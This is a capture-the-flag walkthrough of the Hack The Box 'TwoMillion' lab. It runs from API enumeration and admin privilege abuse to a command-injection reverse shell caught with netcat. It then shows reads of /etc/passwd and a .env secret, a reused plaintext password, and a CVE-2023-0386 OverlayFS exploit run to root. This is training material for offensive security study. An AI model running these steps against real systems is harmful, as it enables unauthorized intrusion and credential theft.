---
title: "HTB TwoMillion: Linux Machine Writeup"
date: 2025-09-21 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, cve-2023-0386, overlayfs, api, command-injection, vpn, ssh, nmap]
description: "HTB TwoMillion Linux machine walkthrough: invite code generation, API admin escalation, VPN command injection, SSH access, and OverlayFS CVE-2023-0386 privilege escalation to root."
image:
  path: /assets/img/posts/htb-twomillion/cover.png
  alt: HTB TwoMillion cover image
---

> Machine: [TwoMillion](https://app.hackthebox.com/machines/TwoMillion) (HTB Linux)  
> Notion: [TwoMillion (HTB Linux)](https://app.notion.com/p/275ce541ac898052a473f3712167ecde)


## Difficulty: Easy

## Enumeration

---

### Nmap

```text
┌──(kali㉿kali)-[~/htb/twomillion]
└─$ nmap -sVC -Pn 10.10.11.221 -T4
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-21 16:52 EDT
Nmap scan report for 10.10.11.221
Host is up (7.7s latency).
Not shown: 504 filtered tcp ports (no-response), 494 closed tcp ports (reset)
PORT   STATE SERVICE    VERSION
22/tcp open  tcpwrapped
|_ssh-hostkey: ERROR: Script execution failed (use -d to debug)
80/tcp open  tcpwrapped
|_http-title: Did not follow redirect to http://2million.htb/

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 54.28 seconds

```

Nmap Result show 2 service 

- `SSH` on PORT `22`
- `HTTP` on PORT `80`

### Web Service

![TwoMillion screenshot 1](/assets/img/posts/htb-twomillion/twomillion-01.png)

**From Source Code analysis `/invite` path.**

![TwoMillion screenshot 2](/assets/img/posts/htb-twomillion/twomillion-02.png)

![TwoMillion screenshot 3](/assets/img/posts/htb-twomillion/twomillion-03.png)

![TwoMillion screenshot 4](/assets/img/posts/htb-twomillion/twomillion-04.png)

We found this script snippet `/invite` page source code.

### `inviteapi.min.js`

![TwoMillion screenshot 5](/assets/img/posts/htb-twomillion/twomillion-05.png)

this code obufuscated and minified we can use [de4js](https://lelinhtinh.github.io/de4js/) or something else for convert to readable format.

Also if we use change eval() with console.log() we can read it on console itself.  

![TwoMillion screenshot 6](/assets/img/posts/htb-twomillion/twomillion-06.png)

```text
function verifyInviteCode(code){var formData={"code":code};$.ajax({type:"POST",dataType:"json",data:formData,url:'/api/v1/invite/verify',success:function(response){console.log(response)},error:function(response){console.log(response)}})}function makeInviteCode(){$.ajax({type:"POST",dataType:"json",url:'/api/v1/invite/how/to/generate',success:function(response){console.log(response)},error:function(response){console.log(response)}})}
```

From the snippet we found out 2 end points.

`/api/v1/invite/how/to/generate`

`/api/v1/invite/verify` 

### `/api/v1/invite/how/to/generate`

```text
                                                                                                                                                            
┌──(kali㉿kali)-[~/htb/twomillion]
└─$ curl -X POST http://2million.htb/api/v1/invite/how/to/generate   
{"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb \/ncv\/i1\/vaivgr\/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."}                                                                                                                                                            
```

It shows It encrypted using `ROT 13` Algorithm 

![TwoMillion screenshot 7](/assets/img/posts/htb-twomillion/twomillion-07.png)

The decrypted message show another endpoint.

- `/api/v1/invite/generate`

### `/api/v1/invite/generate`

```text
┌──(kali㉿kali)-[~/htb/twomillion]
└─$ curl -X POST http://2million.htb/api/v1/invite/generate       
{"0":200,"success":1,"data":{"code":"T0NQMDItTVExTkctUEE1SFQtQTZIRFQ=","format":"encoded"}}                                                                                                                                                            
┌──(kali㉿kali)-[~/htb/twomillion]
└─$ echo T0NQMDItTVExTkctUEE1SFQtQTZIRFQ= | base64 -d
OCP02-MQ1NG-PA5HT-A6HDT   
```

From the data we got a invite code, We try that on

![TwoMillion screenshot 8](/assets/img/posts/htb-twomillion/twomillion-08.png)

## Foothold

---

![TwoMillion screenshot 9](/assets/img/posts/htb-twomillion/twomillion-09.png)

**Source code Analysis** 

![TwoMillion screenshot 10](/assets/img/posts/htb-twomillion/twomillion-10.png)

![TwoMillion screenshot 11](/assets/img/posts/htb-twomillion/twomillion-11.png)

- `/api/v1/user/vpn/generate` endpoint.

Which download a vpn file for us

Now we can Enumerate on the api itself.

### **`/api/v1`**

![TwoMillion screenshot 12](/assets/img/posts/htb-twomillion/twomillion-12.png)

```text
"admin":{"GET":{"\/api\/v1\/admin\/auth":"Check if user is admin"},"POST":{"\/api\/v1\/admin\/vpn\/generate":"Generate VPN for specific user"},"PUT":{"\/api\/v1\/admin\/settings\/update":"Update user settings"}}
```

It show us many endpoints also related to user & admin.

- **/api/v1/admin/auth**
- **/api/v1/admin/vpn/generate**
- **/api/v1/admin/settings/update**

**`/api/v1/admin/auth`**

![TwoMillion screenshot 13](/assets/img/posts/htb-twomillion/twomillion-13.png)

**`/api/v1/admin/vpn/generate`**

![TwoMillion screenshot 14](/assets/img/posts/htb-twomillion/twomillion-14.png)

**`/api/v1/admin/settings/update`**

![TwoMillion screenshot 15](/assets/img/posts/htb-twomillion/twomillion-15.png)

Its replay shows as that Invalid content type. Lets try **`Content-Type: application/json`**

![TwoMillion screenshot 16](/assets/img/posts/htb-twomillion/twomillion-16.png)

Shows **`email`** parameter is missing, Lets add that

![TwoMillion screenshot 17](/assets/img/posts/htb-twomillion/twomillion-17.png)

**`is_admin`** missing

![TwoMillion screenshot 18](/assets/img/posts/htb-twomillion/twomillion-18.png)

**is\_admin should be 0 and 1**

![TwoMillion screenshot 19](/assets/img/posts/htb-twomillion/twomillion-19.png)

**Success.**

RE-try on **`/api/v1/admin/auth`**

![TwoMillion screenshot 20](/assets/img/posts/htb-twomillion/twomillion-20.png)

**We are now admin.**

Now try generate vpn for admin

![TwoMillion screenshot 21](/assets/img/posts/htb-twomillion/twomillion-21.png)

Its replay shows as that Invalid content type. Lets try **`Content-Type: application/json`**

![TwoMillion screenshot 22](/assets/img/posts/htb-twomillion/twomillion-22.png)

Shows **`username`** parameter is missing, Lets add that

![TwoMillion screenshot 23](/assets/img/posts/htb-twomillion/twomillion-23.png)

**The response contains an OpenVPN connection configuration. The configuration is generated via calling an external command, most possibly, in the backend, so it's likely that the endpoint may have a command injection vulnerability.**

![TwoMillion screenshot 24](/assets/img/posts/htb-twomillion/twomillion-24.png)

### REV SHELL

![TwoMillion screenshot 25](/assets/img/posts/htb-twomillion/twomillion-25.png)

```text
                                                                                                                                                            
┌──(kali㉿kali)-[~/htb/twomillion]
└─$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [10.10.16.68] from (UNKNOWN) [10.10.11.221] 35806
bash: cannot set terminal process group (1155): Inappropriate ioctl for device
bash: no job control in this shell
www-data@2million:~/html$ 
```

**cat /etc/passwd**

```text
www-data@2million:~/html$ cat /etc/passwd
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:104::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
pollinate:x:105:1::/var/cache/pollinate:/bin/false
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
syslog:x:107:113::/home/syslog:/usr/sbin/nologin
uuidd:x:108:114::/run/uuidd:/usr/sbin/nologin
tcpdump:x:109:115::/nonexistent:/usr/sbin/nologin
tss:x:110:116:TPM software stack,,,:/var/lib/tpm:/bin/false
landscape:x:111:117::/var/lib/landscape:/usr/sbin/nologin
fwupd-refresh:x:112:118:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
usbmux:x:113:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
mysql:x:114:120:MySQL Server,,,:/nonexistent:/bin/false
admin:x:1000:1000::/home/admin:/bin/bash
memcache:x:115:121:Memcached,,,:/nonexistent:/bin/false
_laurel:x:998:998::/var/log/laurel:/bin/false
www-data@2million:~/html$
```

Shows users as

- `admin`
- `root`

```text
www-data@2million:~/html$ ls -la
ls -la
total 56
drwxr-xr-x 10 root root 4096 Sep 21 18:40 .
drwxr-xr-x  3 root root 4096 Jun  6  2023 ..
-rw-r--r--  1 root root   87 Jun  2  2023 .env
-rw-r--r--  1 root root 1237 Jun  2  2023 Database.php
-rw-r--r--  1 root root 2787 Jun  2  2023 Router.php
drwxr-xr-x  5 root root 4096 Sep 21 18:40 VPN
drwxr-xr-x  2 root root 4096 Jun  6  2023 assets
drwxr-xr-x  2 root root 4096 Jun  6  2023 controllers
drwxr-xr-x  5 root root 4096 Sep 21 18:40 css
drwxr-xr-x  2 root root 4096 Jun  6  2023 fonts
drwxr-xr-x  2 root root 4096 Jun  6  2023 images
-rw-r--r--  1 root root 2692 Jun  2  2023 index.php
drwxr-xr-x  3 root root 4096 Jun  6  2023 js
drwxr-xr-x  2 root root 4096 Jun  6  2023 views
www-data@2million:~/html$ cat .env
cat .env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=
www-data@2million:~/html$ 

```

Found a user name and password. Lets try on `admin` user.

```text
www-data@2million:~/html$ su - admin
Password: SuperDuperPass123

To run a command as administrator (user "root"), use "sudo ".
See "man sudo_root" for details.

admin@2million:~$ 
```

```text
admin@2million:~$ cd /var/mail
admin@2million:/var/mail$ ls -la
ls -la
total 12
drwxrwsr-x  2 root  mail  4096 Jun  2  2023 .
drwxr-xr-x 14 root  root  4096 Jun  6  2023 ..
-rw-r--r--  1 admin admin  540 Jun  2  2023 admin
admin@2million:/var/mail$ cat admin
cat admin
From: ch4p 
To: admin 
Cc: g0blin 
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700
Message-ID: 
X-Mailer: ThunderMail Pro 5.2

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
admin@2million:/var/mail$ 

```

The email shows that it is vulnerble to some CVE’s

```text
admin@2million:/var/mail$ uname -a
uname -a
Linux 2million 5.15.70-051570-generic #202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
admin@2million:/var/mail$ 

```

## Privilege Escalation

---

### **OverlayFS**

A system is likely to be vulnerable if it has a kernel version lower than `6.2`. [**`CVE-2023-0386`**](https://github.com/puckiestyle/CVE-2023-0386)

```text
admin@2million:/tmp/CVE-2023-0386$ ls -la
ls -la
total 1452
drwxrwxr-x 4 admin admin    4096 Sep 21 19:21 .
drwxrwxr-x 3 admin admin    4096 Sep 21 19:19 ..
-rwxrwxr-x 1 admin admin   17160 Sep 21 19:21 exp
-rw-rw-r--r-- 1 admin admin    3093 Sep 21  2025 exp.c
-rwxrwxr-x 1 admin admin 1407736 Sep 21 19:21 fuse
-rw-rw-r--r-- 1 admin admin    5616 Sep 21  2025 fuse.c
-rwxrwxr-x 1 admin admin   16096 Sep 21 19:21 gc
-rw-rw-r--r-- 1 admin admin     549 Sep 21  2025 getshell.c
-rw-rw-r--r-- 1 admin admin     150 Sep 21  2025 Makefile
drwxrwxr-x 3 admin admin    4096 Sep 21 19:21 ovlcap
-rw-rw-r--r-- 1 admin admin     586 Sep 21  2025 README.md
drwxrwxr-x 2 admin admin    4096 Sep 21 19:20 test
admin@2million:/tmp/10.10.16.68/CVE-2023-0386$ ./exp
./exp
uid:1000 gid:1000
[+] mount success
total 8
drwxrwxr-x 1 root   root     4096 Sep 21 19:38 .
drwxrwxr-x 6 root   root     4096 Sep 21 19:38 ..
-rwsrwxrwx 1 nobody nogroup 16096 Jan  1  1970 file
[+] exploit success!
To run a command as administrator (user "root"), use "sudo ".
See "man sudo_root" for details.

root@2million:/tmp/10.10.16.68/CVE-2023-0386# id
id
uid=0(root) gid=0(root) groups=0(root),1000(admin)
```
